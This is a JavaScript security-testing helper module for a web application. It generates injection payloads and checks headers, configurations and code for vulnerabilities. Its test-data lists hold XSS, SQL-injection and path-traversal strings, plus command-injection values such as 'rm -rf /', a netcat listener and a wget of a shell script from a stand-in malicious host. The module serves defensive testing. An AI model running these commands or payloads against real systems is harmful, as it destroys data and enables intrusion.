/**
 * Security Testing Utilities
 * Common utilities and helpers for security testing
 */

const crypto = require('crypto');
const fs = require('fs');
const path = require('path');

class SecurityUtils {
  /**
   * Generate test data for security testing
   */
  static generateTestData() {
    return {
      xssPayloads: [
        '<script>alert("xss")</script>',
        '<img src=x onerror=alert(1)>',
        'javascript:alert(1)',
        '<svg onload=alert(1)>',
        '"><script>alert(1)</script>',
        '<iframe src="javascript:alert(1)"></iframe>',
        '<object data="javascript:alert(1)"></object>',
        '<embed src="javascript:alert(1)">',
        '<link rel="stylesheet" href="javascript:alert(1)">',
        '<style>@import"javascript:alert(1)";</style>'
      ],
      
      sqlInjectionPayloads: [
        "' OR '1'='1",
        "'; DROP TABLE users; --",
        "' UNION SELECT * FROM users --",
        "1' OR '1'='1' --",
        "admin'--",
        "' OR 1=1#",
        "' OR 'a'='a",
        "') OR ('1'='1",
        "' OR 1=1 LIMIT 1 --",
        "1' AND (SELECT COUNT(*) FROM users) > 0 --"
      ],
      
      commandInjectionPayloads: [
        '; ls -la',
        '| cat /etc/passwd',
        '&& whoami',
        '`id`',
        '$(whoami)',
        '; rm -rf /',
        '| nc -l 4444',
        '&& curl malicious.com',
        '; wget malicious.com/shell.sh',
        '| python -c "import os; os.system(\'id\')"'
      ],
      
      pathTraversalPayloads: [
        '../../../etc/passwd',
        '..\\..\\..\\windows\\system32\\drivers\\etc\\hosts',
        '....//....//....//etc/passwd',
        '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
        '..%252f..%252f..%252fetc%252fpasswd',
        '..%c0%af..%c0%af..%c0%afetc%c0%afpasswd',
        '/var/www/../../etc/passwd',
        'file:///etc/passwd',
        '\\..\\..\\..\\etc\\passwd',
        '....\\\\....\\\\....\\\\etc\\\\passwd'
      ],
      
      weakPasswords: [
        '123456',
        'password',
        'admin',
        'test',
        '12345678',
        'qwerty',
        'abc123',
        'password123',
        'admin123',
        'root'
      ],
      
      maliciousFileTypes: [
        { name: 'malware.exe', type: 'application/x-msdownload' },
        { name: 'script.php', type: 'application/x-php' },
        { name: 'shell.jsp', type: 'application/x-jsp' },
        { name: 'backdoor.asp', type: 'application/x-asp' },
        { name: 'virus.bat', type: 'application/x-bat' },
        { name: 'trojan.com', type: 'application/x-com' },
        { name: 'worm.scr', type: 'application/x-scr' },
        { name: 'rootkit.pif', type: 'application/x-pif' }
      ],
      
      sensitiveDataPatterns: [
        /\b\d{3}-\d{2}-\d{4}\b/, // SSN
        /\b\d{4}[\s-]?\d{4}[\s-]?\d{4}[\s-]?\d{4}\b/, // Credit Card
        /\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b/, // Email
        /\b\d{3}[\s-]?\d{3}[\s-]?\d{4}\b/, // Phone
        /\b(?:password|pwd|pass|secret|key|token)\s*[:=]\s*\S+/i // Secrets
      ]
    };
  }

  /**
   * Generate secure random strings for testing
   */
  static generateSecureRandom(length = 32) {
    return crypto.randomBytes(length).toString('hex');
  }

  /**
   * Hash data for comparison in tests
   */
  static hashData(data) {
    return crypto.createHash('sha256').update(data).digest('hex');
  }

  /**
   * Validate security headers
   */
  static validateSecurityHeaders(headers) {
    const requiredHeaders = {
      'x-frame-options': ['DENY', 'SAMEORIGIN'],
      'x-content-type-options': ['nosniff'],
      'x-xss-protection': ['1; mode=block', '0'],
      'strict-transport-security': null, // Any value is acceptable
      'content-security-policy': null,
      'referrer-policy': ['no-referrer', 'no-referrer-when-downgrade', 'origin', 'origin-when-cross-origin', 'same-origin', 'strict-origin', 'strict-origin-when-cross-origin', 'unsafe-url']
    };

    const results = {};
    
    Object.entries(requiredHeaders).forEach(([header, allowedValues]) => {
      const headerValue = headers[header.toLowerCase()];
      
      if (!headerValue) {
        results[header] = { present: false, valid: false };
      } else if (allowedValues === null) {
        results[header] = { present: true, valid: true, value: headerValue };
      } else {
        const isValid = allowedValues.some(allowed => 
          headerValue.toLowerCase().includes(allowed.toLowerCase())
        );
        results[header] = { present: true, valid: isValid, value: headerValue };
      }
    });

    return results;
  }

  /**
   * Check for common security misconfigurations
   */
  static checkSecurityMisconfigurations(config) {
    const issues = [];

    // Check for debug mode in production
    if (config.NODE_ENV === 'production' && config.DEBUG === 'true') {
      issues.push({
        type: 'debug-mode',
        severity: 'high',
        description: 'Debug mode enabled in production'
      });
    }

    // Check for default credentials
    const defaultCreds = [
      { user: 'admin', pass: 'admin' },
      { user: 'admin', pass: 'password' },
      { user: 'root', pass: 'root' },
      { user: 'test', pass: 'test' }
    ];

    defaultCreds.forEach(cred => {
      if (config.ADMIN_USER === cred.user && config.ADMIN_PASSWORD === cred.pass) {
        issues.push({
          type: 'default-credentials',
          severity: 'critical',
          description: `Default credentials detected: ${cred.user}/${cred.pass}`
        });
      }
    });

    // Check for insecure protocols
    if (config.DATABASE_URL && config.DATABASE_URL.startsWith('http://')) {
      issues.push({
        type: 'insecure-protocol',
        severity: 'medium',
        description: 'Database connection uses insecure HTTP protocol'
      });
    }

    // Check for weak encryption
    if (config.ENCRYPTION_ALGORITHM && 
        ['des', 'md5', 'sha1', 'rc4'].includes(config.ENCRYPTION_ALGORITHM.toLowerCase())) {
      issues.push({
        type: 'weak-encryption',
        severity: 'high',
        description: `Weak encryption algorithm: ${config.ENCRYPTION_ALGORITHM}`
      });
    }

    return issues;
  }

  /**
   * Scan code for security vulnerabilities
   */
  static scanCodeForVulnerabilities(code, filename) {
    const vulnerabilities = [];

    // Check for SQL injection patterns
    const sqlPatterns = [
      /\$\{[^}]*\}.*(?:SELECT|INSERT|UPDATE|DELETE)/gi,
      /['"`]\s*\+\s*.*\s*\+\s*['"`].*(?:SELECT|INSERT|UPDATE|DELETE)/gi,
      /query\s*\(\s*['"`][^'"`]*\$\{/gi
    ];

    sqlPatterns.forEach((pattern, index) => {
      const matches = code.match(pattern);
      if (matches) {
        vulnerabilities.push({
          type: 'sql-injection',
          severity: 'high',
          file: filename,
          matches: matches.length,
          description: 'Potential SQL injection vulnerability'
        });
      }
    });

    // Check for XSS patterns
    const xssPatterns = [
      /dangerouslySetInnerHTML/g,
      /innerHTML\s*=\s*.*\+/g,
      /document\.write\s*\(/g,
      /eval\s*\(/g
    ];

    xssPatterns.forEach(pattern => {
      const matches = code.match(pattern);
      if (matches) {
        vulnerabilities.push({
          type: 'xss',
          severity: 'medium',
          file: filename,
          matches: matches.length,
          description: 'Potential XSS vulnerability'
        });
      }
    });

    // Check for command injection patterns
    const commandPatterns = [
      /exec\s*\([^)]*req\./g,
      /spawn\s*\([^)]*req\./g,
      /system\s*\([^)]*req\./g
    ];

    commandPatterns.forEach(pattern => {
      const matches = code.match(pattern);
      if (matches) {
        vulnerabilities.push({
          type: 'command-injection',
          severity: 'high',
          file: filename,
          matches: matches.length,
          description: 'Potential command injection vulnerability'
        });
      }
    });

    // Check for hardcoded secrets
    const secretPatterns = [
      /(?:password|pwd|pass|secret|key|token)\s*[:=]\s*['"][^'"]{8,}['"]/gi,
      /(?:api_key|apikey|access_token|auth_token)\s*[:=]\s*['"][^'"]{16,}['"]/gi
    ];

    secretPatterns.forEach(pattern => {
      const matches = code.match(pattern);
      if (matches) {
        vulnerabilities.push({
          type: 'hardcoded-secrets',
          severity: 'high',
          file: filename,
          matches: matches.length,
          description: 'Potential hardcoded secrets'
        });
      }
    });

    return vulnerabilities;
  }

  /**
   * Generate security test report
   */
  static generateSecurityReport(testResults, outputPath) {
    const report = {
      timestamp: new Date().toISOString(),
      summary: {
        totalTests: testResults.length,
        passed: testResults.filter(t => t.status === 'passed').length,
        failed: testResults.filter(t => t.status === 'failed').length,
        vulnerabilities: testResults.filter(t => t.vulnerabilities && t.vulnerabilities.length > 0).length
      },
      results: testResults,
      recommendations: this.generateRecommendations(testResults)
    };

    if (outputPath) {
      fs.writeFileSync(outputPath, JSON.stringify(report, null, 2));
    }

    return report;
  }

  /**
   * Generate security recommendations based on test results
   */
  static generateRecommendations(testResults) {
    const recommendations = [];
    const vulnerabilityTypes = new Set();

    testResults.forEach(test => {
      if (test.vulnerabilities) {
        test.vulnerabilities.forEach(vuln => {
          vulnerabilityTypes.add(vuln.type);
        });
      }
    });

    // Generate recommendations based on vulnerability types
    const recommendationMap = {
      'sql-injection': 'Use parameterized queries and input validation to prevent SQL injection',
      'xss': 'Implement proper output encoding and Content Security Policy',
      'command-injection': 'Avoid executing user input as commands, use safe alternatives',
      'hardcoded-secrets': 'Move secrets to environment variables or secure key management',
      'weak-encryption': 'Use strong encryption algorithms like AES-256',
      'insecure-protocol': 'Use HTTPS/TLS for all communications',
      'default-credentials': 'Change default credentials and use strong passwords',
      'debug-mode': 'Disable debug mode in production environments'
    };

    vulnerabilityTypes.forEach(type => {
      if (recommendationMap[type]) {
        recommendations.push({
          type,
          recommendation: recommendationMap[type],
          priority: this.getVulnerabilityPriority(type)
        });
      }
    });

    return recommendations.sort((a, b) => {
      const priorityOrder = { 'critical': 0, 'high': 1, 'medium': 2, 'low': 3 };
      return priorityOrder[a.priority] - priorityOrder[b.priority];
    });
  }

  /**
   * Get vulnerability priority based on type
   */
  static getVulnerabilityPriority(type) {
    const priorityMap = {
      'sql-injection': 'critical',
      'command-injection': 'critical',
      'hardcoded-secrets': 'high',
      'xss': 'high',
      'weak-encryption': 'high',
      'default-credentials': 'critical',
      'insecure-protocol': 'medium',
      'debug-mode': 'medium'
    };

    return priorityMap[type] || 'low';
  }

  /**
   * Create test user accounts for security testing
   */
  static createTestUsers() {
    return [
      {
        email: 'security-test-student@example.com',
        password: 'SecureTestPassword123!',
        role: 'student',
        firstName: 'Security',
        lastName: 'TestStudent'
      },
      {
        email: 'security-test-lecturer@example.com',
        password: 'SecureTestPassword123!',
        role: 'lecturer',
        firstName: 'Security',
        lastName: 'TestLecturer'
      },
      {
        email: 'security-test-admin@example.com',
        password: 'SecureTestPassword123!',
        role: 'admin',
        firstName: 'Security',
        lastName: 'TestAdmin'
      }
    ];
  }

  /**
   * Clean up test data after security testing
   */
  static async cleanupTestData(testUsers) {
    // This would typically connect to the database and remove test data
    console.log('Cleaning up security test data...');
    
    // Remove test users
    testUsers.forEach(user => {
      console.log(`Removing test user: ${user.email}`);
    });
    
    // Remove test files
    const testFilesPath = path.join(__dirname, '../test-files');
    if (fs.existsSync(testFilesPath)) {
      fs.rmSync(testFilesPath, { recursive: true, force: true });
    }
    
    console.log('Security test data cleanup completed');
  }

  /**
   * Validate environment configuration for security
   */
  static validateEnvironmentSecurity() {
    const issues = [];
    
    // Check required environment variables
    const requiredVars = [
      'DATABASE_URL',
      'NEXTAUTH_SECRET',
      'NEXTAUTH_URL'
    ];
    
    requiredVars.forEach(varName => {
      if (!process.env[varName]) {
        issues.push({
          type: 'missing-env-var',
          severity: 'high',
          description: `Required environment variable ${varName} is not set`
        });
      }
    });
    
    // Check for development settings in production
    if (process.env.NODE_ENV === 'production') {
      if (process.env.DEBUG === 'true') {
        issues.push({
          type: 'debug-in-production',
          severity: 'high',
          description: 'Debug mode is enabled in production'
        });
      }
      
      if (process.env.NEXTAUTH_URL === 'http://localhost:3000') {
        issues.push({
          type: 'localhost-in-production',
          severity: 'medium',
          description: 'NEXTAUTH_URL is set to localhost in production'
        });
      }
    }
    
    return issues;
  }
}

module.exports = SecurityUtils;